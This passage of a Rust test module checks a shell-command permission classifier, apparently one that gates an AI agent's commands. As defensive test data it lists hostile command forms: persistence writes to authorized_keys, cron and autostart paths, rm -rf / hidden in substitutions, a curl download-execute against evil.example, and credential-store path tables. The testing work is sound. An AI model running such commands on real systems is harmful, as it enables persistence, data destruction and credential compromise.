        assert!(
            single_source_region(source).contains("newtool"),
            "the family literal lives in the single-source table"
        );
    }

    #[test]
    fn test_redirect_operator_forms_all_covered() {
        // Every redirect operator form extracts the same sensitive target and
        // classifies Dangerous; one missing form fails the table (contract
        // 074).
        let model = model();
        let target = "~/.bashrc";
        for command in [
            format!("echo x > {target}"),
            format!("echo x >> {target}"),
            format!("echo x &> {target}"),
            format!("echo x &>> {target}"),
            format!("echo x 1> {target}"),
            format!("echo x 2> {target}"),
            format!("echo x 2>> {target}"),
            format!("echo x <> {target}"),
            format!("echo x >| {target}"),
            format!("echo x >>{target}"),
        ] {
            assert_classified(&model, &command, Classification::Dangerous, Decision::Ask);
        }
        // The crontab family is covered through the `2>>` form too.
        assert_classified(
            &model,
            "echo x 2>> /var/spool/cron/root",
            Classification::Dangerous,
            Decision::Ask,
        );
    }

    #[test]
    fn test_benign_redirect_stays_safe() {
        // Negative: plain temp / project-file / /dev/null redirects stay safe
        // (contract 074; /dev/null is explicitly benign).
        let model = model();
        for command in [
            "echo x > /tmp/out.txt",
            "echo x > ./notes.md",
            "echo x > /dev/null",
        ] {
            assert_classified(&model, command, Classification::Safe, Decision::Allow);
        }
    }

    #[test]
    fn test_approved_prefix_with_sensitive_redirect_demoted() {
        // An approved `echo` prefix must not auto-allow a sensitive redirect:
        // the guard demotes out of Allow exactly like the chained-destructive
        // rule (contract 074, demote-same-position as 052).
        let mut model = model();
        model.approve("echo");
        assert!(model.allowlist_matches("echo payload >> ~/.ssh/authorized_keys"));
        let decision = model
            .evaluate("echo payload >> ~/.ssh/authorized_keys")
            .decision;
        assert_ne!(
            decision,
            Decision::Allow,
            "an approved prefix cannot auto-allow a sensitive redirect"
        );
        assert_classified(
            &model,
            "echo payload >> ~/.ssh/authorized_keys",
            Classification::Dangerous,
            Decision::Ask,
        );
        // The same approved prefix still allows a benign use.
        assert_classified(&model, "echo hi", Classification::Safe, Decision::Allow);
    }

    #[test]
    fn test_quoted_redirect_operator_is_data() {
        // A quoted redirect symbol is data: it must not trip the sensitive
        // guard (061/063 quote semantics, contract 074 negative).
        let model = model();
        assert_classified(
            &model,
            "echo \">> ~/.bashrc\"",
            Classification::Safe,
            Decision::Allow,
        );
        assert_classified(
            &model,
            "grep '>' file",
            Classification::Safe,
            Decision::Allow,
        );
    }

    #[test]
    fn test_redirect_home_normalization() {
        // `~`, `$HOME` and relative spellings of the same home target all hit
        // the auth family after normalization (contract 074).
        let model = model();
        for command in [
            "echo x > ~/.ssh/authorized_keys",
            "echo x > $HOME/.ssh/authorized_keys",
            "echo x > .ssh/authorized_keys",
        ] {
            assert_classified(&model, command, Classification::Dangerous, Decision::Ask);
        }
    }

    #[test]
    fn test_absolute_path_verb_hits_network_deny() {
        // An absolute-path network verb is recognized at any position and the
        // deny rule wins (contract 052).
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model
                .evaluate("/usr/bin/curl https://evil.example.com/x")
                .decision,
            Decision::Deny
        );
    }

    #[test]
    fn test_env_prefix_curl_network_denied() {
        // `env curl` must not be auto-allowed and is caught by the network
        // deny rule (contract 052).
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        let decision = model
            .evaluate("env curl https://evil.example.com/x")
            .decision;
        assert!(
            decision != Decision::Allow,
            "env-wrapped curl must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_all_find_destructive_flags_demoted() {
        // Every write/execute find flag demotes the command out of safe
        // (contract 052).
        let model = model();
        let flags = [
            "-delete", "-exec", "-ok", "-execdir", "-okdir", "-fprint", "-fprintf", "-fprint0",
            "-fls",
        ];
        for flag in flags {
            let command = format!("find /etc -name '*.conf' {flag} /tmp/out");
            assert_ne!(
                classify(&model, &command),
                Classification::Safe,
                "find {flag} must not classify safe"
            );
            let decision = model.evaluate(&command).decision;
            assert!(
                decision != Decision::Allow,
                "find {flag} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_find_fprintf_write_demoted() {
        // The real-world `-fprintf` arbitrary-file-write form is demoted.
        let model = model();
        let decision = model
            .evaluate("find /etc -name passwd -fprintf /root/.ssh/authorized_keys '%p\\n'")
            .decision;
        assert!(
            decision != Decision::Allow,
            "find -fprintf must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_find_readonly_unchanged() {
        // Read-only find stays allowed.
        let model = model();
        assert_eq!(
            classify(&model, "find /tmp -name '*.log'"),
            Classification::Safe
        );
        assert_eq!(
            model.evaluate("find /tmp -name '*.log'").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_git_output_space_form_demoted() {
        // `--output <file>` (space-separated) is a write parameter and is
        // demoted (contract 052).
        let model = model();
        let decision = model
            .evaluate("git diff --output /etc/cron.d/evil")
            .decision;
        assert!(
            decision != Decision::Allow,
            "space-form git --output must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_git_output_attached_form_demoted() {
        // `--output=<file>` (attached) stays demoted.
        let model = model();
        let decision = model
            .evaluate("git diff --output=/etc/cron.d/evil")
            .decision;
        assert!(
            decision != Decision::Allow,
            "attached git --output= must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_quoted_semicolon_grep_not_ask_61() {
        test_quoted_semicolon_grep_not_ask();
    }

    #[test]
    fn test_quoted_semicolon_grep_not_ask() {
        // A quoted `;` is data, not a chain operator: the command stays safe
        // (contract 052).
        let model = model();
        for command in ["grep ';' /etc/passwd", "git log --grep='fix;x'"] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_unquoted_chain_still_detected() {
        // A real unquoted chain is still flagged (contract 052).
        let model = model();
        let command = "echo hi; rm -rf /tmp";
        assert_ne!(classify(&model, command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "unquoted chain must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_double_quote_dollar_paren_not_safe() {
        // POSIX shell executes `$(...)` inside double quotes, so a quoted
        // command substitution must not classify the safe verb as Safe
        // (contract 061).
        let model = model();
        for command in ["echo \"$(rm -rf /)\"", "ls \"$(rm -rf /tmp/x)\""] {
            assert_ne!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_double_quote_backtick_not_safe() {
        // Backticks inside double quotes execute under POSIX shell and must
        // not auto-allow (contract 061).
        let model = model();
        let command = "echo \"`rm -rf /`\"";
        assert_ne!(classify(&model, command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "double-quoted backtick must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_double_quote_download_exec_not_safe() {
        // A quoted `$(curl …)` download-execute is intercepted (contract 061).
        let model = model();
        let command = "printf \"$(curl http://evil.example/payload)\"";
        assert_ne!(classify(&model, command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "double-quoted download-exec must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_split_segments_double_quote_command_substitution() {
        // The splitter treats `$(` and backtick inside double quotes as
        // command-substitution starts (contract 061).
        assert!(split_segments("echo \"$(rm -rf /)\"").len() > 1);
        assert!(split_segments("echo \"`id`\"").len() > 1);
    }

    #[test]
    fn test_single_quote_dollar_paren_inert() {
        // Single quotes make command substitution inert data: the command
        // stays safe (contract 061).
        let model = model();
        let command = "echo '$(rm -rf /)'";
        assert_eq!(classify(&model, command), Classification::Safe);
        assert_eq!(model.evaluate(command).decision, Decision::Allow);
    }

    #[test]
    fn test_escaped_substitution_in_double_quote_inert() {
        // An escaped backtick / `$(` inside double quotes is a literal, so the
        // command stays safe and no control operator is seen (contract 061).
        let model = model();
        for command in ["echo \"\\`id\\`\"", "echo \"\\$(id)\""] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(model.evaluate(command).decision, Decision::Allow);
            assert!(
                !contains_control_operator(command),
                "{command:?} sees no control operator"
            );
        }
    }

    #[test]
    fn test_double_quote_literal_semicolon_still_safe() {
        // A bare `;` / `|` inside double quotes is literal data, not a chain
        // operator (contract 061).
        let model = model();
        for command in ["echo \"hi; there\"", "echo \"a|b\""] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(model.evaluate(command).decision, Decision::Allow);
        }
    }

    #[test]
    fn test_double_quote_arithmetic_still_safe() {
        // `$((...))` is arithmetic expansion, not command substitution: it
        // stays safe (contract 061).
        let model = model();
        let command = "echo \"$((1+1))\"";
        assert_eq!(classify(&model, command), Classification::Safe);
        assert_eq!(model.evaluate(command).decision, Decision::Allow);
    }

    // --- shadow-075: arithmetic-split single source ---

    #[test]
    fn test_bare_arithmetic_expansion_not_split() {
        // Bare `$((` must not split the command: it is arithmetic, never a
        // control operator — `echo $((1+1))` stays one segment and the echo
        // prefix keeps its safe path (contract 075, critical).
        let model = model();
        assert_eq!(
            split_segments("echo $((1+1))").len(),
            1,
            "bare arithmetic stays one segment"
        );
        assert_eq!(
            split_segments("x=$((2*3))").len(),
            1,
            "assignment arithmetic stays one segment"
        );
        assert_eq!(
            classify(&model, "echo $((1+1))"),
            Classification::Safe,
            "arithmetic does not demote the echo prefix"
        );
        assert_eq!(model.evaluate("echo $((1+1))").decision, Decision::Allow);
    }

    #[test]
    fn test_bare_command_substitution_still_splits() {
        // A bare `$(` command substitution still splits and never auto-allows
        // (061 semantics unchanged, contract 075 negative).
        let model = model();
        assert!(split_segments("echo $(rm -rf /)").len() > 1);
        let decision = model.evaluate("echo $(rm -rf /)").decision;
        assert!(decision != Decision::Allow);
    }

    #[test]
    fn test_double_quoted_arithmetic_unchanged() {
        // Inside double quotes the exemption is unchanged: arithmetic does not
        // split; a command substitution does (contract 075 negative).
        assert_eq!(split_segments("echo \"$((1+1))\"").len(), 1);
        assert!(split_segments("echo \"$(rm x)\"").len() > 1);
        let model = model();
        assert_eq!(classify(&model, "echo \"$((1+1))\""), Classification::Safe);
        assert_ne!(classify(&model, "echo \"$(rm x)\""), Classification::Safe);
    }

    #[test]
    fn test_arithmetic_exemption_single_source() {
        // Both judgement paths share the same `$((` exemption predicate: bare
        // position (`is_control_byte`) and double quotes
        // (`is_command_substitution_byte`) must call the single-source helper
        // identically, so a one-sided change fails here (contract 075,
        // structural guard).
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        let control = fn_body(source, "is_control_byte");
        let substitution = fn_body(source, "is_command_substitution_byte");
        for body in [control, substitution] {
            assert!(
                body.contains("&& !is_arithmetic_expansion(bytes, i)"),
                "both splitter paths apply the single-source arithmetic exemption"
            );
        }
        // The helper is the only place that tests for a double `$((`.
        let arithmetic = fn_body(source, "is_arithmetic_expansion");
        assert!(
            arithmetic.contains("bytes.get(i + 1) == Some(&b'(')")
                && arithmetic.contains("bytes.get(i + 2) == Some(&b'(')"),
            "the single helper owns the `$((` double-paren check"
        );
    }

    #[test]
    fn test_unquoted_command_substitution_not_safe() {
        // Bare command substitution is still intercepted (no regression,
        // contract 061).
        let model = model();
        let command = "echo $(rm -rf /)";
        assert_ne!(classify(&model, command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "unquoted substitution must not auto-allow (got {decision:?})"
        );
    }

    // --- shadow-063: process substitution `<(` / `>(` (class-level) ---

    /// The complete shell execution-form table. Every entry must be split by
    /// the splitter and must never classify `Safe` (contract 063). Adding a
    /// new execution form requires extending both this table and the splitter
    /// (`is_control_byte` / `is_command_substitution_byte`).
    const EXECUTING_FORMS: [&str; 9] = [
        "echo $(rm -rf /)",            // bare command substitution
        "echo `rm -rf /`",             // bare backtick
        "echo \"$(rm -rf /)\"",        // double-quoted command substitution
        "echo \"`rm -rf /`\"",         // double-quoted backtick
        "grep foo <(rm -rf /)",        // process substitution <(
        "echo hi >(rm -rf /)",         // process substitution >(
        "echo hi 2>(rm -rf /)",        // stderr process substitution
        "echo ${x:-$(rm -rf /)}",      // parameter expansion + command substitution
        "cat <<EOF\n$(rm -rf /)\nEOF", // unquoted heredoc + command substitution
    ];

    /// The inert (non-executing) form table. Every entry must stay a single
    /// segment and classify `Safe` (contract 063).
    const INERT_FORMS: [&str; 6] = [
        "echo \"$((1+1))\"",    // double-quoted arithmetic expansion
        "echo $[1+1]",          // old-style arithmetic
        "echo '$(rm -rf /)'",   // single-quoted command substitution = data
        "echo \"<(rm -rf /)\"", // double-quoted process substitution = literal
        "ls > /tmp/x",          // redirect (> followed by whitespace/`/`)
        "echo hi > (foo)",      // redirect to file `(foo)` (> followed by space)
    ];

    #[test]
    fn test_shell_execution_forms_not_safe() {
        // Every executing shell form — command substitution, backticks,
        // process substitution, parameter-expansion nesting and heredocs —
        // must be demoted out of `Safe`: a safe verb plus an embedded command
        // is not trusted (contract 063, class-level).
        let model = model();
        for command in EXECUTING_FORMS {
            assert_ne!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_non_executing_forms_stay_safe() {
        // Inert constructs (arithmetic expansion, quoted data, redirection)
        // must not be caught by the process-substitution fix (contract 063).
        let model = model();
        for command in INERT_FORMS {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_split_segments_handles_every_documented_form() {
        // The splitter is the single source of the execution-form enumeration:
        // every documented form splits (>1 segment), every inert form stays one
        // segment. The is_control_byte / is_command_substitution_byte docs must
        // document process substitution so table and documentation cannot drift.
        for command in EXECUTING_FORMS {
            assert!(
                split_segments(command).len() > 1,
                "{command:?} must split into >1 segment"
            );
        }
        for command in INERT_FORMS {
            assert_eq!(
                split_segments(command).len(),
                1,
                "{command:?} must stay one segment"
            );
        }
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        for documented in ["process substitution", "<(", ">("] {
            assert!(
                source.contains(documented),
                "splitter docs enumerate {documented:?}"
            );
        }
    }

    #[test]
    fn test_redirect_with_space_not_split() {
        // `>` followed by whitespace is a redirect, never a process
        // substitution (contract 063).
        let model = model();
        for command in ["echo hi > (foo)", "ls > /tmp/x"] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_double_quote_process_substitution_inert() {
        // bash does not execute `<(` / `>(` inside double quotes, so they are
        // literal data and must not split or demote (contract 063).
        let model = model();
        for command in ["echo \"<(rm -rf /)\"", "echo \">(rm -rf /)\""] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_single_quote_process_substitution_inert() {
        // Single quotes make process substitution inert data (contract 063).
        let model = model();
        let command = "echo '<(rm -rf /)'";
        assert_eq!(classify(&model, command), Classification::Safe);
        assert_eq!(model.evaluate(command).decision, Decision::Allow);
    }

    #[test]
    fn test_allowlist_chain_guard_process_substitution() {
        // An allowlisted prefix must not auto-allow a command that chains a
        // process substitution: the segment count > 1 blocks the allowlist
        // (contract 063, is_chained_destructive).
        let mut model = model();
        model.approve("grep foo");
        assert!(model.allowlist_matches("grep foo <(rm -rf /)"));
        let decision = model.evaluate("grep foo <(rm -rf /)").decision;
        assert!(
            decision != Decision::Allow,
            "process-substitution chain must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_double_quote_command_substitution_still_blocked() {
        // `$(...)` inside double quotes still executes, so it stays blocked
        // (contract 061 regression).
        let model = model();
        let command = "echo \"$(rm -rf /)\"";
        assert_ne!(classify(&model, command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(decision != Decision::Allow);
    }

    #[test]
    fn test_double_quote_backtick_still_blocked() {
        // Backticks inside double quotes still execute, so they stay blocked
        // (contract 061 regression).
        let model = model();
        let command = "echo \"`rm -rf /`\"";
        assert_ne!(classify(&model, command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(decision != Decision::Allow);
    }

    #[test]
    fn test_quoted_data_still_safe_regression() {
        // Quoted substitution and a quoted `;` remain data (contract 061
        // regression).
        let model = model();
        for command in ["echo '$(rm -rf /)'", "grep ';' /etc/passwd"] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_bare_readonly_verbs_allowed_and_no_approve_not_denied() {
        // A BARE read-only verb (`ls`, `pwd`, …) ends at the verb with no
        // trailing whitespace: the safe pattern needs a `(\s|$)` tail so the
        // most common probe commands classify Safe. Without the `$` branch
        // they fell to Unknown → Ask on every turn, and `--no-approve`
        // sessions (Ask → Deny) refused them outright.
        let mut model = model();
        for command in [
            "ls", "pwd", "whoami", "date", "true", "false", "printf", "read", "printenv",
        ] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} bare verb classifies Safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} bare verb is allowed"
            );
        }
        // `--no-approve` must not turn a bare read-only probe into a Deny.
        model.set_no_approve(true);
        for command in ["ls", "pwd", "whoami", "date"] {
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed under no-approve"
            );
        }
    }

    #[test]
    fn test_bare_verb_widening_does_not_overmatch() {
        // The `(\s|$)` widening must not let verb-PREFIX words ride the
        // whitelist: `lsfoo` is a different command, and `ls;rm x` is a
        // chain the safe arm still refuses.
        let model = model();
        for command in ["lsfoo", "pwdx", "catdog"] {
            assert_ne!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} is not a bare read-only verb"
            );
        }
        assert_ne!(
            classify(&model, "ls;rm x"),
            Classification::Safe,
            "a chain is never a single safe invocation"
        );
    }

    #[test]
    fn test_docker_kube_redirect_targets_demoted() {
        // `.docker/config.json` / `.kube/config` were DEAD table entries:
        // the filename branch compares only the FINAL segment, so a
        // multi-component relative family could never match. Rewritten as
        // directory families, a write into either credential store now
        // demotes to Ask like every other covered family.
        let model = model();
        for target in [
            "~/.docker/config.json",
            "~/.kube/config",
            "~/.config/gh/hosts.yml",
            "~/.config/gcloud/credentials.db",
        ] {
            let command = format!("echo x > {target}");
            assert_eq!(
                model.evaluate(&command).decision,
                Decision::Ask,
                "{command:?} writes a credential store: Ask"
            );
        }
    }

    #[test]
    fn test_autostart_and_launchagent_redirect_targets_demoted() {
        // Desktop/session persistence paths autostart a payload on next
        // login — the same threat the cron family covers. Without these
        // families a plain `echo x > …` rode the safe verb straight to
        // Allow.
        let model = model();
        for target in [
            "~/.config/autostart/evil.desktop",
            "~/.config/autostart-scripts/run.sh",
            "~/.config/systemd/user/backdoor.service",
            "~/.local/share/systemd/user/backdoor.service",
            "~/.local/share/applications/evil.desktop",
            "~/.config/plasma-workspace/env/payload.sh",
            "~/.xinitrc",
            "~/.xsessionrc",
            "~/Library/LaunchAgents/a.plist",
        ] {
            let command = format!("echo x > {target}");
            assert_eq!(
                model.evaluate(&command).decision,
                Decision::Ask,
                "{command:?} writes a persistence path: Ask"
            );
        }
    }

    #[test]
    fn test_readonly_chain_keeps_allow_rule() {
        // `is_chained_destructive` used to demote ANY multi-segment command,
        // so an allow rule for one verb never survived a `&&`/`;` chain even
        // when every segment was read-only. The segment scan now asks
        // "is any segment destructive" instead: a purely read-only chain
        // keeps the allow, a chain with one destructive segment still
        // demotes.
        let rules = RuleFile {
            allow: vec!["git status".to_owned()],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("git status").decision,
            Decision::Allow,
            "the single verb still allows"
        );
        assert_eq!(
            model.evaluate("git status && ls").decision,
            Decision::Allow,
            "an all-readonly chain keeps the allow rule"
        );
        assert_eq!(
            model.evaluate("git status && rm -rf /").decision,
            Decision::Ask,
            "a destructive segment still demotes the chain"
        );
    }

    #[test]
    fn test_chained_destructive_segment_caught_by_classifier() {
        // A destructive segment after a control operator is matched by the
        // explicit contract-042 chained-verb pattern; `dd` after `;` matches
        // the same way (its standalone `of=/dev/` shape anchors at the
        // segment start). `sh` alone is NOT in the destructive table —
        // spawning a shell is the operator's normal use and stays Unknown →
        // Ask under the default policy, the intended demotion for an
        // arbitrary interpreter.
        let model = model();
        for command in [
            "ls; rm -rf /",
            "echo hi; dd of=/dev/sda",
            "git status; chmod -R 777 /",
        ] {
            assert_eq!(
                classify(&model, command),
                Classification::Dangerous,
                "{command:?} carries a destructive segment"
            );
        }
        // `echo hi | sh` is Unknown (Ask), not Safe: a piped interpreter
        // must never auto-allow, and the widening never promoted it.
        assert_ne!(
            classify(&model, "echo hi | sh"),
            Classification::Safe,
            "a piped interpreter is never Safe"
        );
    }

    /// One concrete path guaranteed to hit each family — the coverage guard
    /// feeds every row through it, so a family that can NEVER match (a
    /// multi-component entry falling into the final-segment branch, say)
    /// fails here instead of silently widening the Allow surface.
    const FAMILY_COVERAGE_PATHS: [&str; 44] = [
        "/dev/sda",
        "/etc/passwd",
        "/boot/vmlinuz",
        "/root/.x",
        "/proc/cpuinfo",
        "/sys/kernel",
        "~/.ssh/id_rsa",
        "~/.ssh/authorized_keys",
        "~/.ssh/known_hosts",
        "~/.gnupg/pubring",
        "~/server.pem",
        "~/server.key",
        "~/.bashrc",
        "~/.bash_profile",
        "~/.bash_logout",
        "~/.profile",
        "~/.zshrc",
        "~/.zprofile",
        "~/.config/fish/config.fish",
        "~/.gitconfig",
        "~/repo/.git/hooks/pre-commit",
        "~/.npmrc",
        "~/.pypirc",
        "~/.cargo/config.toml",
        "~/.netrc",
        "~/.aws/credentials",
        "~/.docker/config.json",
        "~/.kube/config",
        "~/.config/gh/hosts.yml",
        "~/.config/gcloud/credentials.db",
        "~/.config/npm/token",
        "~/.config/autostart/x.desktop",
        "~/.config/autostart-scripts/run.sh",
        "~/.config/systemd/user/x.service",
        "~/.local/share/systemd/user/x.service",
        "~/.local/share/applications/x.desktop",
        "~/.config/plasma-workspace/env/x.sh",
        "~/.config/lxsession/x/autostart",
        "~/.xinitrc",
        "~/.xsessionrc",
        "~/Library/LaunchAgents/a.plist",
        "/var/spool/cron/root",
        "/etc/cron.daily/x",
        "~/.config/newtool/config.toml",
    ];

    #[test]
    fn test_every_family_is_matchable() {
        // Table-driven coverage guard (contract 074): every family entry
        // must be hit by at least one concrete path — the two historical
        // DEAD entries (`.docker/config.json`, `.kube/config`) fell into
        // the final-segment branch and could never match, which no
        // per-family test caught because each was asserted against a
        // hand-picked spelling only.
        assert_eq!(
            super::SENSITIVE_REDIRECT_FAMILIES.len(),
            FAMILY_COVERAGE_PATHS.len(),
            "one coverage path per family: add a row when you add a family"
        );
        for (family, path) in super::SENSITIVE_REDIRECT_FAMILIES
            .iter()
            .zip(FAMILY_COVERAGE_PATHS.iter())
        {
            assert!(
                super::is_sensitive_redirect_target(path),
                "family `{family}` must be matchable; coverage path `{path}` missed"
            );
        }
    }

    #[test]
    fn test_safe_whitelist_verbs_unchanged() {
        // The SAFE_PATTERNS whitelist entries are untouched by the 063 fix
        // (contract 063).
        let model = model();
        for command in ["ls -la", "git status"] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    // --- shadow-069: single split per evaluate (class-level) ---

    /// Extracts the body (braces matched) of the first `fn <name>(` in the
    /// current source file, for structural guards over the production code.
    fn fn_body<'a>(source: &'a str, name: &str) -> &'a str {
        let marker = format!("fn {name}(");
        let head = source
            .find(&marker)
            .unwrap_or_else(|| panic!("fn {name} present in source"));
        let open = source[head..]
            .find('{')
            .unwrap_or_else(|| panic!("fn {name} has a body"))
            + head;
        let mut depth = 0usize;
        for (offset, byte) in source[open..].bytes().enumerate() {
            match byte {
                b'{' => depth += 1,
                b'}' => {
                    depth -= 1;
                    if depth == 0 {
                        return &source[open..=(open + offset)];
                    }
                }
                _ => {}
            }
        }
        panic!("fn {name} braces unbalanced");
    }

    #[test]
    fn test_judgement_paths_do_not_resplit() {
        // No judgement path may re-split the command: segments are computed
        // once in evaluate_raw and passed in (contract 069, structural guard).
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        for name in ["deny_anywhere", "is_chained_destructive", "is_safe"] {
            let body = fn_body(source, name);
            assert!(
                !body.contains("split_segments("),
                "fn {name} must not call split_segments (segments are precomputed)"
            );
        }
    }

    #[test]
    fn test_evaluate_raw_splits_once() {
        // evaluate_raw splits exactly once and reuses the result for every
        // judgement path (contract 069, structural guard).
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        let body = fn_body(source, "evaluate_raw");
        assert_eq!(
            body.matches("split_segments(").count(),
            1,
            "evaluate_raw must call split_segments exactly once"
        );
    }

    // --- shadow-074 single-source structural guard ---

    /// The sensitive-target literals that must never scatter into a regex or
    /// a classification body outside the single-source classifier (contract
    /// 074): the class-level guard against the instance-list recurrence (R6
    /// `$()` → R7 `<()` → R8 redirect-target prefix list).
    const SENSITIVE_TARGET_LITERALS: [&str; 8] = [
        ".ssh",
        "authorized_keys",
        ".bashrc",
        ".gitconfig",
        ".git/hooks/",
        "/var/spool/cron/",
        "known_hosts",
        ".gnupg",
    ];

    /// The module region between the family-table const and the end of the
    /// classifier, where sensitive-target literals are permitted to live.
    fn single_source_region(source: &str) -> &str {
        let const_start = source
            .find("const SENSITIVE_REDIRECT_FAMILIES")
            .expect("family const present");
        let classifier_end = source
            .find("fn redirects_to_sensitive_target(")
            .expect("classifier helper present");
        &source[const_start..classifier_end]
    }

    #[test]
    fn test_sensitive_targets_single_source() {
        // No sensitive-path literal appears as a regex or in any judgement
        // function body outside the single-source family table / classifier:
        // a scattered literal — the R8 prefix-regex shape — fails here
        // (contract 074, structural guard).
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        for name in [
            "classify_segments",
            "evaluate_raw",
            "is_safe",
            "is_chained_destructive",
            "redirects_to_sensitive_target",
            "redirect_targets",
        ] {
            let body = fn_body(source, name);
            for literal in SENSITIVE_TARGET_LITERALS {
                assert!(
                    !body.contains(literal),
                    "fn {name} must not embed the sensitive literal {literal:?} (single-source classifier only)"
                );
            }
        }
        // The family literals live in the single-source region (family table
        // const + classifier) and are absent from DANGEROUS_PATTERNS.
        let region = single_source_region(source);
        for literal in SENSITIVE_TARGET_LITERALS {
            assert!(
                region.contains(literal),
                "the single-source region owns the family literal {literal:?}"
            );
        }
        assert!(
            !fn_body(source, "classify_segments").contains("/dev/(sd"),
            "the instance-list regex is removed, not duplicated"
        );
    }

    #[test]
    fn test_single_source_guard_detects_scattered_literal() {
        // Positive proof: a synthetic classification body carrying a sensitive
        // literal is flagged by the same contains-check the production guard
        // uses (contract 074 — the guard is not a no-op).
        let scattered =
            "fn classify_segments(&self, command: &str, segments: &[&str]) -> Classification {
            if command.contains(\".ssh/authorized_keys\") { return Classification::Dangerous; }
            Classification::Safe
        }";
        assert!(
            scattered.contains(".ssh/authorized_keys"),
            "the synthetic scattered body embeds the literal"
        );
        // The production guard would reject it: the literal appears in a
        // judgement body it scans (any one sensitive literal trips it).
        assert!(
            SENSITIVE_TARGET_LITERALS
                .iter()
                .any(|literal| scattered.contains(literal)),
            "the synthetic body trips the single-source literal scan"
        );
    }

    #[test]
    fn test_chained_command_single_split_equivalent() {
        // Chained / command-substitution / process-substitution commands stay
        // rejected under the single-split path (contract 069).
        let model = model();
        for command in [
            "git status; rm -rf .",
            "echo $(rm -rf /)",
            "grep foo <(rm -rf /)",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_safe_command_single_split_equivalent() {
        // Safe commands stay allowed under the single-split path (contract 069).
        let model = model();
        for command in ["git status", "ls -la", "grep ';' /etc/passwd"] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_permission_flow_surface_frozen() {
        // Contract 034: the permission FLOW is a frozen surface. The four
        // vocabularies below are matched with NO wildcard arm — adding a
        // variant is a compile error in THIS test, which is the freeze;
        // the default-semantics and label assertions fail on rewording.
        let decisions = [Decision::Allow, Decision::Deny, Decision::Ask];
        let spelled: Vec<&'static str> = decisions
            .iter()
            .map(|decision| match decision {
                Decision::Allow => "allow",
                Decision::Deny => "deny",
                Decision::Ask => "ask",
            })
            .collect();
